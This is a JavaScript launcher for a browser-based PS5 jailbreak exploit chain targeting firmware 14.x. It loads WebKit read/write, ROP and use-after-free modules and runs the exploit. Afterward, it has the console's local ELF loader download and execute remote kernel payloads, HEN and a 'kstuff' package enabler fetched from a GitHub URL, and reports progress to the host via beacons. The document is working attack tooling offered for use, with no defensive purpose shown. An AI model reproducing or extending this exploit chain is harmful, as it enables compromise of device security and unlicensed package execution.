//#region Errors
window.onerror = function (message, source, line, column, error) {
  let msg = message;

  if (error && error.stack) {
    msg += `\n${error.stack}`;
  } else {
    msg += `\n@${source}:${line}:${column}`;
  }

  logger.error(msg);
  return true;
};

window.onunhandledrejection = function (event) {
  const err = event.reason;

  let msg = err && err.message ? err.message : String(err);

  if (err && err.stack) {
    msg += `\n${err.stack}`;
  }

  logger.error(msg);
};
//#endregion

//#region Loader
const LOAD_TIMEOUT_MS = 15000;
const CACHE_TAG = String(Date.now());

function load_script(src) {
  return new Promise((resolve, reject) => {
    const script = document.createElement('script');
    const timer = setTimeout(() => {
      cleanup();
      reject(new Error(`Timeout loading script: ${src}`));
    }, LOAD_TIMEOUT_MS);

    function cleanup() {
      clearTimeout(timer);
      script.onload = null;
      script.onerror = null;
      script.remove();
    }

    script.src = src.includes('?') ? src : `${src}?v=${CACHE_TAG}`;
    script.onload = () => {
      cleanup();
      resolve();
    };
    script.onerror = () => {
      cleanup();
      reject(new Error(`Failed to load script: ${src}`));
    };

    document.head.appendChild(script);
  });
}

async function fetch_poc_source() {
  const name =
    typeof globalThis.POC_SCRIPT === 'string' && globalThis.POC_SCRIPT ? globalThis.POC_SCRIPT : 'payload.js';
  const response = await fetch(`src/poc/${name}?v=${CACHE_TAG}`);
  if (!response.ok) throw new Error('POC_FETCH_' + response.status);
  globalThis.POC_SOURCE = await response.text();
  globalThis.POC_SOURCE_NAME = name;
}
//#endregion

//#region Bootstrap
async function main() {
  // Cache-bust every asset: the Guide caches repeated asset URLs across
  // page loads AND reboots, so a static URL silently serves a stale file
  // after edits (proven 2026-12-09: patched boot.js never took effect).
  await load_script('src/core.js?v=' + Date.now());
  logger.init();

  version.init();

  if (version.console !== 5) throw new Error(`Unsupported console ${version.console}`);

  await load_script(`src/firmware/offsets/${FW_VERSION}.js?v=${Date.now()}`);
  if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {
    throw new Error(`Offsets do not match firmware ${FW_VERSION}`);
  }
  if (OFFSETS.calibrated === false) {
    logger.info(`offsets: placeholder values for ${FW_VERSION}`);
  }
  await load_script(`src/firmware/calibration/${FW_VERSION}.js?v=${Date.now()}`);
  if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {
    throw new Error(`Calibration does not match firmware ${FW_VERSION}`);
  }
  if (!GEOMETRY.calibrated) {
    logger.info(`geometry: placeholder values for ${FW_VERSION}`);
  }
  if (FW_VERSION === '14.10' && (globalThis.POC_SCRIPT === 'payload.probe757.js' || globalThis.POC_SCRIPT === 'payload.probe757.exp.js')) {
    globalThis.POC_SCRIPT = 'payload.probe1410.js';
    logger.info('firmware 14.10: selecting payload.probe1410.js');
  }
  await load_script('src/firmware/impl.js?v=' + Date.now());
  await load_script('src/webkit/arw.js?v=' + Date.now());
  await load_script('src/native/boot.js?v=' + Date.now());
  await load_script('src/native/rop.js?v=' + Date.now());
  await load_script('src/native/call.js?v=' + Date.now());
  await load_script('src/native/arena.js?v=' + Date.now());
  await load_script('src/userland.js?v=' + Date.now());

  const result = await arw_main();

  if (!result.ok) {
    logger.error(`verdict: ${result.verdict}`);
    return result;
  }

  logger.info(`pid = ${result.verdict}`);
  if (typeof uaf_exhaust === 'function') {
    try {
      uaf_exhaust();
    } catch (error) {
      const msg = String((error && error.message) || error);
      logger.error('UAF_ERR ' + msg);
      beacon('UAF', 'CTX_ERR|' + msg.slice(0, 80));
      flush_beacons();
    }
  }
  return result;
}
//#endregion

//#region Inkjet launcher UI
const inkjet = {
  status: null,
  jailbreakBtn: null,
  henBtn: null,
  payloads: null,
  kstuffBtn: null,
  kstuffBusy: false,
  kstuffLoaded: false,
  running: false,
  jailbroken: false,
  attempted: false,
  henBusy: false,
  henPollTimer: null,
  stateTimer: null,
  hostState: null,
  progress: null,
};

function inkjetSetStatus(text, kind) {
  if (!inkjet.status) return;
  inkjet.status.textContent = String(text);
  inkjet.status.className = kind || '';
}

function inkjetShowBanner() {
  // Keep the pre-exploit DOM/heap identical to the calibrated layout. Decoding
  // an <img> before the probe shifts WebKit's bmalloc layout and can break the
  // calibrated THENABLE winner. Insert the banner only after a successful run.
  if (!document.getElementById('kraken-banner-style')) {
    const style = document.createElement('style');
    style.id = 'kraken-banner-style';
    style.textContent =
      '#kraken-banner{display:block;width:calc(100% + 40px);max-width:none;height:auto;' +
      'margin:-18px -20px 12px;border:0;border-radius:0;}' +
      '#status.busy::before{content:"";display:inline-block;width:12px;height:12px;' +
      'margin-right:8px;vertical-align:-1px;border:2px solid #3c7c93;' +
      'border-top-color:#7ee0ff;border-radius:50%;animation:inkjet-spin .8s linear infinite;}' +
      '@keyframes inkjet-spin{to{transform:rotate(360deg)}}' +
      '#inkjet-progress{display:none;position:relative;height:6px;margin:10px 0 2px;' +
      'overflow:hidden;border-radius:3px;background:#22303a;}' +
      '#inkjet-progress.on{display:block;}' +
      '#inkjet-progress::after{content:"";position:absolute;top:0;bottom:0;left:0;' +
      'width:35%;background:linear-gradient(90deg,#2b6678,#7ee0ff);border-radius:3px;' +
      'animation:inkjet-bar 1.1s ease-in-out infinite;}' +
      '@keyframes inkjet-bar{0%{left:-35%}100%{left:100%}}';
    document.head.appendChild(style);
  }
  const panel = document.getElementById('inkjet');
  if (!panel) return;
  if (!document.getElementById('inkjet-progress')) {
    const progress = document.createElement('div');
    progress.id = 'inkjet-progress';
    if (inkjet.status && inkjet.status.parentNode === panel) {
      panel.insertBefore(progress, inkjet.status.nextSibling);
    } else {
      panel.appendChild(progress);
    }
    inkjet.progress = progress;
  }
  if (!document.getElementById('kraken-banner')) {
    const img = document.createElement('img');
    img.id = 'kraken-banner';
    img.src = 'assets/kraken-banner.jpg';
    img.alt = 'Kraken';
    panel.insertBefore(img, panel.firstChild);
  }
}

function inkjetReport(tag, data) {
  try {
    if (typeof send_beacon_sync === 'function') {
      send_beacon_sync(tag, String(data));
      return;
    }
  } catch (ignore_sync) {}
  try {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', `/beacon/${tag}`, false);
    xhr.send(String(data));
  } catch (ignore_async) {}
}

function inkjetSetProgress(on) {
  if (!inkjet.progress) inkjet.progress = document.getElementById('inkjet-progress');
  if (inkjet.progress) inkjet.progress.classList.toggle('on', !!on);
}

function inkjetApplyHostState(state) {
  if (!state || typeof state.jailbroken !== 'boolean') return;
  inkjet.hostState = state;
  if (inkjet.running) return;
  if (state.jailbroken) {
    inkjet.jailbroken = true;
    if (inkjet.jailbreakBtn) {
      inkjet.jailbreakBtn.disabled = true;
      inkjet.jailbreakBtn.textContent = 'Jailbreak active';
    }
    if (inkjet.henBtn) {
      inkjet.henBtn.hidden = false;
      if (!inkjet.henBusy) {
        inkjet.henBtn.disabled = false;
        inkjet.henBtn.textContent = (state.hen_running || state.shellui) ? 'Reload HEN' : 'Load HEN';
      }
    }
    inkjetRevealKstuff();
    if (inkjet.henBusy) return;
    if (state.shellui) {
      inkjetSetStatus('Jailbreak already active — HEN is running. Back out to Home to show the Toolbox.', 'ok');
    } else if (state.hen_running) {
      inkjetSetStatus('Jailbreak already active — HEN daemon is up but ShellUI/Toolbox is not connected yet. Back out to Home and wait, or press Reload HEN.', 'busy');
    } else {
      const hs = state.hen_status || {};
      const fresh = hs.updated && (Date.now() / 1000 - hs.updated) < 120;
      if (fresh && hs.state && hs.state !== 'idle' && hs.state !== 'live' && hs.message) {
        inkjetSetStatus(hs.message, (hs.state === 'failed' || hs.state === 'stalled') ? 'err' : 'busy');
      } else {
        inkjetSetStatus('Jailbreak already active — press Load HEN.', 'ok');
      }
    }
    return;
  }
  if (!inkjet.attempted && !inkjet.henBusy) {
    if (inkjet.jailbreakBtn) {
      inkjet.jailbreakBtn.disabled = false;
      inkjet.jailbreakBtn.textContent = 'Jailbreak';
    }
    if (inkjet.henBtn) {
      inkjet.henBtn.hidden = true;
      inkjet.henBtn.disabled = true;
      inkjet.henBtn.textContent = 'Load HEN';
    }
    inkjetHideKstuff();
    inkjetSetStatus("Ready — press Jailbreak to start the probe.", '');
  }
}

function inkjetRefreshState() {
  return new Promise((resolve) => {
    if (inkjet.running) { resolve(); return; }
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', '/inkjet/status?t=' + Date.now(), true);
      xhr.timeout = 4000;
      xhr.onload = function () {
        try {
          if (xhr.status >= 200 && xhr.status < 300) {
            const state = JSON.parse(xhr.responseText || '{}');
            inkjetApplyHostState(state);
          }
        } catch (ignore_state) {}
        resolve();
      };
      xhr.onerror = function () { resolve(); };
      xhr.ontimeout = function () { resolve(); };
      xhr.send();
    } catch (ignore_xhr) { resolve(); }
  });
}

function inkjetSetHenBusy(busy) {
  inkjet.henBusy = busy;
  if (inkjet.henBtn) {
    inkjet.henBtn.disabled = busy || !inkjet.jailbroken;
    inkjet.henBtn.textContent = busy ? 'Loading HEN…' : 'Load HEN';
  }
  inkjetSetProgress(busy);
}

function inkjetSetHenReady(message) {
  inkjet.henBusy = false;
  if (inkjet.henBtn) {
    inkjet.henBtn.disabled = false;
    inkjet.henBtn.textContent = 'Reload HEN';
  }
  inkjetSetProgress(false);
  inkjetSetStatus(message || 'HEN is up. Press Reload HEN if it did not appear.', 'ok');
}

function inkjetHenFailed(message) {
  inkjetSetHenBusy(false);
  if (inkjet.henBtn) inkjet.henBtn.textContent = 'Retry HEN';
  inkjetSetStatus(message, 'err');
}

function inkjetLoadHenUrl(url) {
  let tries = 0;
  inkjetSetHenBusy(true);
  inkjetSetStatus('Loading HEN — downloading bootstrapper on console… please wait.', 'busy');

  function report(data) {
    inkjetReport('HEN_PULL', data);
  }

  function attempt() {
    tries++;
    let settled = false;
    try {
      const xhr = new XMLHttpRequest();
      const target = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(url) + '&t=' + Date.now();
      xhr.open('GET', target, true);
      xhr.timeout = 120000;
      xhr.onload = function () {
        if (settled) return;
        settled = true;
        const txt = String(xhr.responseText || '');
        const done = txt.indexOf('boot step: done') >= 0;
        const welcome = txt.indexOf('welcome to AniketosHEN') >= 0;
        report(`tries=${tries}|status=${xhr.status}|len=${txt.length}|done=${done ? 1 : 0}|welcome=${welcome ? 1 : 0}`);
        if (welcome || done) {
          inkjetSetHenReady('HEN is up — welcome to AniketosHEN. Press Reload HEN to reload without re-jailbreaking.');
        } else if (xhr.status >= 200 && xhr.status < 300) {
          inkjetSetHenBusy(false);
          inkjetSetStatus('Bootstrapper sent — if HEN does not appear, press Load HEN / Reload HEN to retry.', 'busy');
        } else {
          inkjetHenFailed(`Load HEN returned HTTP ${xhr.status}. Press Load HEN to retry.`);
        }
      };
      xhr.onerror = function () {
        if (settled) return;
        settled = true;
        if (tries < 20) {
          setTimeout(attempt, 600);
          return;
        }
        report(`tries=${tries}|status=error`);
        inkjetHenFailed('Load HEN failed to reach socksrv :9021. Press Load HEN to retry.');
      };
      xhr.ontimeout = function () {
        if (settled) return;
        settled = true;
        const txt = String(xhr.responseText || '');
        const done = txt.indexOf('boot step: done') >= 0;
        report(`tries=${tries}|status=timeout|len=${txt.length}|done=${done ? 1 : 0}`);
        inkjetHenFailed('Load HEN timed out. Press Load HEN to retry.');
      };
      xhr.send();
    } catch (error) {
      inkjetHenFailed('Load HEN error: ' + String((error && error.message) || error));
    }
  }

  attempt();
}

function inkjetPollHenHost() {
  const started = Date.now();
  if (inkjet.henPollTimer) clearTimeout(inkjet.henPollTimer);

  function poll() {
    if (!inkjet.henBusy) return;
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', '/hen/status?t=' + Date.now(), true);
      xhr.timeout = 5000;
      xhr.onload = function () {
        if (!inkjet.henBusy) return;
        let st = null;
        try { st = JSON.parse(xhr.responseText || '{}'); } catch (ignore_json) {}
        if (st && (st.state === 'live' || st.state === 'done')) {
          inkjetSetHenReady((st.message || 'HEN is up.') + ' Back out to Home to show the overlay and Toolbox. Press Reload HEN to reload without re-jailbreaking.');
          return;
        }
        if (st && st.state === 'stalled') {
          inkjetHenFailed((st.message || 'Bootstrapper sent, but HEN did not report ready.') + ' Press Retry HEN to try again without re-jailbreaking.');
          return;
        }
        if (st && st.state === 'failed') {
          inkjetHenFailed((st.message || 'HEN load failed.') + ' Press Retry HEN to try again without re-jailbreaking.');
          return;
        }
        if (st && st.state === 'sent') {
          inkjetSetStatus('Bootstrapper sent — back out to Home now (Circle or PS → Home) so HEN can inject the Toolbox.', 'busy');
        } else if (st && st.state === 'booting') {
          inkjetSetStatus('Back out to Home now so HEN can inject the Toolbox' + (st.message ? ' — ' + st.message : '') + '.', 'busy');
        } else if (st && st.state !== 'idle' && st.message) {
          inkjetSetStatus(st.message, 'busy');
        } else if (st && st.state === 'idle') {
          inkjetSetStatus('Starting HEN bootstrapper… please wait.', 'busy');
        }
        if (Date.now() - started > 180000) {
          inkjetHenFailed('HEN boot status timed out. Press Load HEN to retry.');
          return;
        }
        inkjet.henPollTimer = setTimeout(poll, 1000);
      };
      xhr.onerror = function () {
        if (inkjet.henBusy) inkjet.henPollTimer = setTimeout(poll, 1500);
      };
      xhr.ontimeout = function () {
        if (inkjet.henBusy) inkjet.henPollTimer = setTimeout(poll, 1500);
      };
      xhr.send();
    } catch (ignore_poll) {
      if (inkjet.henBusy) inkjet.henPollTimer = setTimeout(poll, 1500);
    }
  }

  poll();
}

function inkjetLoadHenHost() {
  inkjetSetHenBusy(true);
  inkjetSetStatus('Requesting HEN bootstrapper from host… after it is sent, back out to Home so the Toolbox can load.', 'busy');
  try {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', '/beacon/HEN_LOAD', true);
    xhr.setRequestHeader('Content-Type', 'text/plain');
    xhr.onload = function () {
      inkjetPollHenHost();
    };
    xhr.onerror = function () {
      inkjetHenFailed('Could not request HEN from host. Press Load HEN to retry.');
    };
    xhr.send('ui=inkjet&force=1&t=' + Date.now());
  } catch (error) {
    inkjetHenFailed('Could not request HEN from host: ' + String((error && error.message) || error));
  }
}

function inkjetLoadHen() {
  if (!inkjet.jailbroken || inkjet.henBusy) return;
  if (globalThis.HEN_AUTOLOAD_URL) {
    inkjetLoadHenUrl(globalThis.HEN_AUTOLOAD_URL);
  } else {
    inkjetLoadHenHost();
  }
}

// ps5-kstuff-ng (14xx build) — the kernel-support payload / FPKG enabler.
// motosquid targets PS5 14.00-14.10, so the 14.xx build (kstuff-14xx.elf) is
// used; the plain kstuff.elf is 13.60-and-below only and the two are NOT
// interchangeable. It is loaded the same way HEN is: a ?uri request to elfldr/
// socksrv on 127.0.0.1:9021 (http to 127.0.0.1 is exempt from mixed-content
// blocking, so it works from https/GitHub). The URL must be an UNCOMPRESSED
// host — GitHub Pages gzips .elf and elfldr's sceHttp fetch cannot inflate it,
// so raw.githubusercontent.com is used. Change owner/repo/branch if you fork.
const KSTUFF_URL =
  'https://raw.githubusercontent.com/zecoxao/zecoxao.github.io/main/motosquid/payloads/kstuff-14xx.elf';

function inkjetSetKstuffBusy(busy) {
  inkjet.kstuffBusy = busy;
  if (inkjet.kstuffBtn) {
    inkjet.kstuffBtn.disabled = busy || !inkjet.jailbroken;
    inkjet.kstuffBtn.textContent = busy
      ? 'Loading kstuff…'
      : inkjet.kstuffLoaded
        ? 'Reload kstuff'
        : 'Load kstuff (FPKG)';
  }
}

function inkjetRevealKstuff() {
  if (inkjet.payloads) inkjet.payloads.hidden = false;
  if (inkjet.kstuffBtn) {
    inkjet.kstuffBtn.hidden = false;
    if (!inkjet.kstuffBusy) inkjet.kstuffBtn.disabled = false;
  }
}

function inkjetHideKstuff() {
  if (inkjet.payloads) inkjet.payloads.hidden = true;
  if (inkjet.kstuffBtn) {
    inkjet.kstuffBtn.hidden = true;
    inkjet.kstuffBtn.disabled = true;
  }
}

function inkjetLoadKstuff() {
  if (!inkjet.jailbroken || inkjet.kstuffBusy) return;
  let tries = 0;
  inkjetSetKstuffBusy(true);
  inkjetSetStatus('Loading kstuff — downloading FPKG enabler on console… please wait.', 'busy');

  function attempt() {
    tries++;
    let settled = false;
    try {
      const xhr = new XMLHttpRequest();
      const target = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(KSTUFF_URL) + '&t=' + Date.now();
      xhr.open('GET', target, true);
      xhr.timeout = 120000;
      xhr.onload = function () {
        if (settled) return;
        settled = true;
        inkjet.kstuffLoaded = true;
        inkjetSetKstuffBusy(false);
        inkjetReport('KSTUFF_PULL', `tries=${tries}|status=${xhr.status}|len=${String(xhr.responseText || '').length}`);
        if (xhr.status >= 200 && xhr.status < 300) {
          inkjetSetStatus('kstuff sent — FPKG enabler is up. Press Reload kstuff to re-run it.', 'ok');
        } else {
          inkjetSetStatus(`Load kstuff returned HTTP ${xhr.status}. Press Reload kstuff to retry.`, 'err');
        }
      };
      xhr.onerror = function () {
        if (settled) return;
        settled = true;
        if (tries < 20) {
          setTimeout(attempt, 600);
          return;
        }
        inkjetSetKstuffBusy(false);
        inkjetReport('KSTUFF_PULL', `tries=${tries}|status=error`);
        inkjetSetStatus('Load kstuff failed to reach socksrv :9021. Press Reload kstuff to retry.', 'err');
      };
      xhr.ontimeout = function () {
        if (settled) return;
        settled = true;
        inkjetSetKstuffBusy(false);
        inkjetReport('KSTUFF_PULL', `tries=${tries}|status=timeout`);
        inkjetSetStatus('Load kstuff timed out. Press Reload kstuff to retry.', 'err');
      };
      xhr.send();
    } catch (error) {
      inkjetSetKstuffBusy(false);
      inkjetSetStatus('Load kstuff error: ' + String((error && error.message) || error), 'err');
    }
  }

  attempt();
}

async function inkjetStartJailbreak() {
  if (inkjet.running || inkjet.jailbroken) return;
  inkjet.running = true;
  inkjet.attempted = true;
  if (inkjet.jailbreakBtn) inkjet.jailbreakBtn.disabled = true;
  if (inkjet.henBtn) { inkjet.henBtn.hidden = true; inkjet.henBtn.disabled = true; }
  inkjetHideKstuff();
  inkjetSetStatus('Running jailbreak exploit — keep this page open…', 'busy');
  try {
    const result = await main();
    inkjet.running = false;
    if (result && result.ok && globalThis.PS5_PROBE_SUCCESS === true) {
      inkjet.jailbroken = true;
      inkjetShowBanner();
      inkjetSetStatus(`Jailbreak complete — ready to load HEN (pid ${result.verdict}).`, 'ok');
      if (inkjet.henBtn) {
        inkjet.henBtn.hidden = false;
        inkjet.henBtn.disabled = false;
        try { inkjet.henBtn.focus(); } catch (ignore_focus) {}
      }
      inkjetRevealKstuff();
      if (globalThis.HEN_AUTO_LOAD === true) setTimeout(inkjetLoadHen, 250);
    } else {
      const verdict = result && result.verdict ? result.verdict : 'unknown';
      const reason = globalThis.PS5_PROBE_MESSAGE || verdict;
      inkjetSetStatus(`Jailbreak failed (${reason}) — close and reopen User's Guide to retry.`, 'err');
    }
  } catch (error) {
    inkjet.running = false;
    inkjetSetStatus(`Jailbreak error: ${String((error && error.message) || error).slice(0, 160)}`, 'err');
  }
}

function inkjetInit() {
  inkjet.status = document.getElementById('status');
  inkjet.jailbreakBtn = document.getElementById('btn-jailbreak');
  inkjet.henBtn = document.getElementById('btn-hen');
  inkjet.payloads = document.getElementById('payloads');
  inkjet.kstuffBtn = document.getElementById('btn-kstuff');
  if (inkjet.jailbreakBtn) inkjet.jailbreakBtn.addEventListener('click', inkjetStartJailbreak);
  if (inkjet.henBtn) inkjet.henBtn.addEventListener('click', inkjetLoadHen);
  if (inkjet.kstuffBtn) inkjet.kstuffBtn.addEventListener('click', inkjetLoadKstuff);
  inkjetRefreshState().then(() => {
    if (globalThis.AUTO_JAILBREAK === true && !inkjet.jailbroken) {
      setTimeout(inkjetStartJailbreak, 50);
    } else if (globalThis.HEN_AUTO_LOAD === true && inkjet.jailbroken && !inkjet.henBusy && !(inkjet.hostState && inkjet.hostState.shellui)) {
      setTimeout(inkjetLoadHen, 50);
    }
  });
  inkjet.stateTimer = setInterval(inkjetRefreshState, 4000);
}

if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', inkjetInit);
} else {
  inkjetInit();
}
//#endregion
